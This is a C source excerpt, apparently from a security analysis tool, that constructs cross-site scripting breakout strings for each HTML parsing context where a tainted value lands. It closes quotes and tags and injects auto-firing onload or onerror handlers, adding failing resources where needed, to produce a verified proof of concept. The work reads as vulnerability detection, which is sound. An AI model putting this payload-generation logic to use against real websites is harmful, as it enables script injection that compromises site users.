    af = autofire_of(lo->tag, lo->tag_n);
    if (af < 0 && !autofire_svg_nested(lo)) return n;
    ev = af < 0 ? "onload" : AUTOFIRE[af].event;
    res = af < 0 ? NULL : AUTOFIRE[af].resource;
    /* THE SEPARATOR BETWEEN THE CLOSED VALUE AND THE NEXT ATTRIBUTE NAME, which is where §13.2.5 gives two
       spellings and where a written-down one made the whole family unsatisfiable from a fragment.
         - whitespace: §13.2.5.39 "After attribute value (quoted) state" switches to §13.2.5.32 "Before
           attribute name state" directly. It is also the ONLY exit an UNQUOTED value has — §13.2.5.38
           "Attribute value (unquoted) state" leaves on whitespace, `&` and `>` and appends everything else,
           the solidus included — which is why the second spelling is offered only where a quote closed one.
         - U+002F SOLIDUS: §13.2.5.39 switches to §13.2.5.40 "Self-closing start tag state", whose "Anything
           else" is an unexpected-solidus-in-tag parse error that RECONSUMES in the before attribute name
           state. §13.2 tree construction is error-recovering, so that recovery is the normative behaviour and
           not a quirk. */
    seps[0] = solve_delivered_byte(d, ' ') ? " " : (*q && solve_delivered_byte(d, '/')) ? "/" : NULL;
    seps[1] = NULL;
    /* WHERE THE QUOTE ALSO LEAVES ANOTHER CONTEXT'S STATE, that context names the bytes that must follow it
       (solve_joint_after_exit: an eval reading the same value needs §12.4's comment there), and this context's
       own tokenizer decides whether those bytes are a separator, by the same splice-and-re-parse the unquoted
       state is told apart by. That spelling is emitted beside this state's own, not instead of it: whether the
       other context runs before this sink is the page's order, which the fire decides. */
    need = *q ? solve_joint_after_exit(j, q) : "";
    if (need && *need && (!seps[0] || strcmp(seps[0], need) != 0)) {
        char cont[16];
        int k = snprintf(cont, sizeof cont, "%s%s", q, need);

        CHECK(k > 0 && (size_t)k < sizeof cont, "solve_html: a joint continuation did not fit its buffer");
        /* The filler takes the page's closing quote as its value, as the escape's own tail does. */
        if (solve_delivered_ok(d, cont) && continuation_starts_attribute(witness, at, cont, *q == '"' ? "=\"" : "='"))
            seps[1] = need;
    }
    for (int s_i = 0; s_i < 2; s_i++) {
        if (!(sep = seps[s_i])) continue;
        /* …AND WHAT THAT CHOICE COSTS THE VALUES. Reaching §13.2.5.39 again is what makes a solidus a separator at
           all, and only a QUOTED value gets there; an unquoted one would swallow the solidus and everything after
           it as more value. So the solidus spelling quotes every value it writes, and the whitespace spelling
           leaves them as they were. */
        vq = *sep == '/' ? q : "";
        /* THE TEMPLATE'S OWN CLOSING QUOTE IS ABSORBED BY A FILLER ATTRIBUTE, or there is none to absorb: an
           unquoted hole has no trailing quote of the page's to land inside. */
        if (*q) {
            int k = snprintf(tail, sizeof tail, "%s%s=%s", sep, SOLVE_HTML_PAD, q);
            CHECK(k > 0 && (size_t)k < sizeof tail, "solve_html: the escape's filler attribute did not fit");
        } else {
            tail[0] = 0;
        }
        if (!res) {
            /* Fires on insertion, or at the nested svg's pop, alone — the handler is the whole escape. */
            emit_one(emit, user, &n, d, "%s%s%s=%s%s%s%s", q, sep, ev, vq, solve_witness(), vq, tail);
        } else if (name_is(lo->attr, lo->attr_n, res)) {
            /* The hole is the resource, so the payload's own leading bytes are the row's failing value: nothing
               for an `img`, whose empty src fails with no fetch, and `x` for the others. A page prefix before
               the hole stays part of the address, which then has to fail by its fetch. */
            emit_one(emit, user, &n, d, "%s%s%s%s=%s%s%s%s", AUTOFIRE[af].fails, q, sep, ev, vq, solve_witness(), vq,
                     tail);
        } else if (!has_attribute(lo->el, res)) {
            /* THE ELEMENT NEEDS A RESOURCE AND HAS NONE, so the escape SUPPLIES one that fails. This is the case a
               rule reading "only where the hole sits in that very attribute" refused, and refusing it is what left
               `<img alt='{hole}'>` with no `<`-free escape at all: the img dispatches `error` for a src that does
               not load, and an element carrying no src yet is one this escape may give a src to. Where it already
               carries one, §13.2.5.33's duplicate-attribute rule discards ours and the page's still loads — which
               is why the question is asked of the element and not assumed either way. */
            char rs[32];

            failing_resource(rs, sizeof rs, af, vq);
            emit_one(emit, user, &n, d, "%s%s%s%s%s=%s%s%s%s", q, sep, rs, sep, ev, vq, solve_witness(), vq, tail);
        }
    }
    return n;
}

/* An event handler content attribute's value is a program (HTML §8.1.8.1 "Event handlers"), so its hole is left in ECMAScript's
   grammar and the value stays open. The program is what the tokenizer decoded, so a byte that would end the value, or that
   does not arrive as itself, is written as a character reference (§13.2.5.73). */
typedef struct { HoleState st; const SolveDelivered *d; SolveHtmlEmit emit; void *user; int built; } HandlerHole;

static int handler_byte_needs_reference(const HandlerHole *h, char c) {
    if (c == '&' || !solve_delivered_byte(h->d, c)) return 1;
    if (h->st == HOLE_ATTR_UNQUOTED) return strchr(" \t\n\f\r>\"'`=<", c) != NULL;
    return c == (h->st == HOLE_ATTR_DOUBLE ? '"' : '\'');
}

static void handler_emit(void *u, const char *breakout) {
    HandlerHole *h = u;
    char *out = reclaim_malloc(strlen(breakout) * 6 + 1), *o = out;

    const char *const witness = strstr(breakout, solve_witness()), *const after = witness + strlen(solve_witness());

    CHECK(out != NULL, "solve_html: OOM writing a handler's breakout into its attribute");
    DCHECK(witness != NULL, "a script breakout was built around no witness");
    for (const char *c = breakout; *c; c++) {
        /* The witness stays whole, since a run is recognised by it; it holds no byte any of these values ends at. */
        if (c >= witness && c < after) { *o++ = *c; continue; }
        DCHECK((unsigned char)*c < 0x80, "a script breakout holds a byte outside ASCII, which no one-byte reference writes");
        if (handler_byte_needs_reference(h, *c)) o += sprintf(o, "&#%d;", *c);
        else *o++ = *c;
    }
    *o = 0;
    emit_one(h->emit, h->user, &h->built, h->d, "%s", out);
    free(out);
}

static int construct_handler(HoleState st, const Locate *lo, const SolveDelivered *d, SolveHtmlEmit emit, void *user) {
    const size_t loclen = sizeof SOLVE_HTML_LOCATOR - 1, jslen = sizeof SOLVE_JS_LOCATOR - 1;
    const char *at = memmem(lo->val, lo->val_n, SOLVE_HTML_LOCATOR, loclen);
    HandlerHole h = { st, d, emit, user, 0 };
    SolveDelivered all;
    size_t head;
    char *js;

    DCHECK(at != NULL, "a handler attribute was named the locator's place and its value does not hold it");
    if (!event_handler_attribute_is(lo->el, (const char *)lo->attr, lo->attr_n)) return 0;
    head = (size_t)(at - (const char *)lo->val);
    js = reclaim_malloc(lo->val_n - loclen + jslen + 1);
    CHECK(js != NULL, "solve_html: OOM copying a handler's program");
    memcpy(js, lo->val, head);
    memcpy(js + head, SOLVE_JS_LOCATOR, jslen);
    memcpy(js + head + jslen, at + loclen, lo->val_n - head - loclen);
    js[lo->val_n - loclen + jslen] = 0;
    /* Every byte has a spelling here, so which arrive is asked of the spelling. */
    solve_delivered_all(&all);
    solve_js_breakouts(js, &all, handler_emit, &h);
    free(js);
    return h.built;
}

/* ONE OCCURRENCE: parse the witness, name the state its bytes are in, construct that state's escape. A state
   with no escape rule CRASHES here naming itself — that is the work queue, and it is a different thing from a
   search that has not solved (CLAUDE.md forbids asserting on THAT). */
static int breakouts_at(const char *witness, size_t after, const SolveDelivered *d, const SolveJoint *j,
                        SolveHtmlEmit emit, void *user) {
    lxb_html_document_t *doc = dom_document_create();
    lxb_status_t status;
    Locate lo;
    int n = 0;

    CHECK(doc != NULL, "solve_html: OOM parsing a sink output for its breakout context");
    status = html_parse_document(doc, DOM_PARSE_ROOT_PRIVATE, HTML_SCRIPTING_DISABLED,
                                 (const lxb_char_t *)witness, strlen(witness));
    /* AN ALLOCATION FAILURE AND NOTHING ELSE, WHICH IS WHY IT IS A `CHECK`. §13.2 makes EVERY byte sequence a
       parseable document — there is no ill-formed input an HTML parser may reject — so a non-OK status is
       Lexbor reporting that it could not get memory, which is the condition the sibling CHECK one line up
       already treats as always-fatal. What stood here was a DFAIL whose own message said all of this and
       then compiled itself out of the one build where running on past an OOM does the damage. */
    CHECK(status == LXB_STATUS_OK, "solve_html: OOM parsing a sink output for its breakout context");
    if (!locate(doc, &lo)) {
        dom_document_destroy(doc);
        /* THE TOKEN THAT CONSUMED THE LOCATOR BUILT NO NODE, AND THAT IS A SEARCH THAT HAS NOT SOLVED — never
           a `@WHY`. What is parsed here is the string the PAGE'S OWN CODE handed the sink, so these bytes are
           not a value this engine computed and an abort on them hands any page a switch that ends the whole
           document's analysis: a DCHECK asserts this codebase's own logic is correct and may only stand on a
           value this codebase produced. A DFAIL stood here, and three shapes of ordinary markup reach it —
           each measured against the real Lexbor parse rather than reasoned about:
             `<div id=a id={hole}>`      §13.2.5.33's closing paragraph removes a duplicate attribute from the
                                         token, so the value the locator is in is never given to an element;
             `<div>x<!DOCTYPE {hole}>`   a DOCTYPE token outside the initial insertion mode is ignored;
             `<div class={hole}`         eof-in-tag discards the whole tag token.
           RESIDUAL, NAMED. This answers 0 for holes whose TOKENIZER state does have an exit — all three above
           sit in a state that leaves on `>` — so an escape exists and is not constructed. WHAT THE NEXT DIFF
           BUILDS is a state reading that does not go through the TREE: `attr_state_of` and `tag_open_is_live`
           already put a differential question to the real parser instead of to the DOM, and the same
           splice-and-re-parse asks whether a `>` spliced in behind the locator ended a tag, for a token that
           no node records. ITS ABSENCE SHOWS as a sink whose search reports `probes == payloads` while its
           witness does contain the locator — a context was observed and nothing was derived from it. */
        return 0;
    }
    switch (lo.kind) {
    case LOC_TEXT:
        /* IN FOREIGN CONTENT THE HOLDER'S NAME IS THE WRONG QUESTION, so it is not asked there. The element
           names `text_state_of` reads are §13.2.6's HTML dispatch — "in head" hands `title` to the generic
           RCDATA algorithm, "in body" hands `xmp` to the raw text one — and §13.2.6.5 "The rules for parsing
           tokens in foreign content" runs none of it: an SVG `title` holds ordinary data-state text, which
           the name table would answer RCDATA for and prefix with a `</title>` nothing needs. What foreign
           content adds instead is the one state the tree cannot report, so the real parser is asked. */
        n = construct(lo.foreign ? (tag_open_is_live(witness, after) ? HOLE_DATA : HOLE_CDATA)
                                 : text_state_of(lo.tag, lo.tag_n),
                      &lo, d, j, witness, after, emit, user);
        break;
    case LOC_COMMENT:
        n = construct(HOLE_COMMENT, &lo, d, j, witness, after, emit, user);
        break;
    case LOC_ATTR_VALUE:
        DCHECK(lo.el != NULL,
               "the real parse reported the attacker bytes in an attribute VALUE and named no element "
               "that owns it — the escape asks the owner whether it already carries the resource its own "
               "handler needs (HTML 13.2.5.33 duplicate-attribute), so a value with no owner would be "
               "given one blind");
        n = construct(attr_state_of(witness, after), &lo, d, j, witness, after, emit, user);
        n += construct_handler(attr_state_of(witness, after), &lo, d, emit, user);
        break;
    case LOC_ATTR_NAME:
        DCHECK(lo.el != NULL,
               "the real parse reported the attacker bytes in an attribute NAME and named no element that "
               "carries it — the escape asks that owner whether it auto-fires and whether it already holds "
               "the resource its handler needs, so a name with no owner would be answered for blind");
        n = construct(HOLE_ATTR_NAME, &lo, d, j, witness, after, emit, user);
        break;
    case LOC_TAG_NAME:
        n = construct(HOLE_TAG_NAME, &lo, d, j, witness, after, emit, user);
        break;
    default:
        DFAIL("the locator was placed by a node kind this derivation does not name");
        break;
    }
    dom_document_destroy(doc);
    return n;
}

int solve_html_breakouts(const char *output, const SolveDelivered *d, const SolveJoint *j, SolveHtmlEmit emit,
                        void *user) {
    size_t loclen = sizeof SOLVE_HTML_LOCATOR - 1, olen;
    const char *p;
    int n = 0;

    DCHECK(output != NULL && emit != NULL && d != NULL,
           "the HTML breakout derivation was asked for the context of nothing, with nowhere to put what it "
           "derives, or with no statement of which bytes this source can carry — the constraint is half the "
           "solve (see solve_html.h), so a derivation without one constructs escapes that cannot arrive");
    DCHECK(strstr(output, SOLVE_HTML_LOCATOR) != NULL,
           "the HTML breakout derivation was handed a sink output that does not carry the context locator - "
           "the probe candidate substitutes it AT THE SOURCE, so an output without it is a write the probe "
           "never reached and there is no context in it to read");
    olen = strlen(output);
    for (p = output; (p = strstr(p, SOLVE_HTML_LOCATOR)) != NULL; p += loclen) {
        size_t off = (size_t)(p - output);
        char *w = reclaim_malloc(olen + 1), *q;

        CHECK(w != NULL, "solve_html: OOM building the witness for one locator occurrence");
        memcpy(w, output, olen + 1);
        /* EACH OCCURRENCE IS MEASURED IN ITS OWN STATE. A page that writes the source's value twice puts it in
           two contexts, and one payload has to break out of whichever one it is read in — so every other
           occurrence is renamed to the same-length inert token and this one is the only locator in the parse.
           Each context contributes its own candidate; the ONE that fires is the verified PoC. */
        for (q = w; (q = strstr(q, SOLVE_HTML_LOCATOR)) != NULL; q += loclen)
            if ((size_t)(q - w) != off) memcpy(q, SOLVE_HTML_ELIDE, loclen);
        n += breakouts_at(w, off + loclen, d, j, emit, user);
        free(w);
    }
    return n;
}
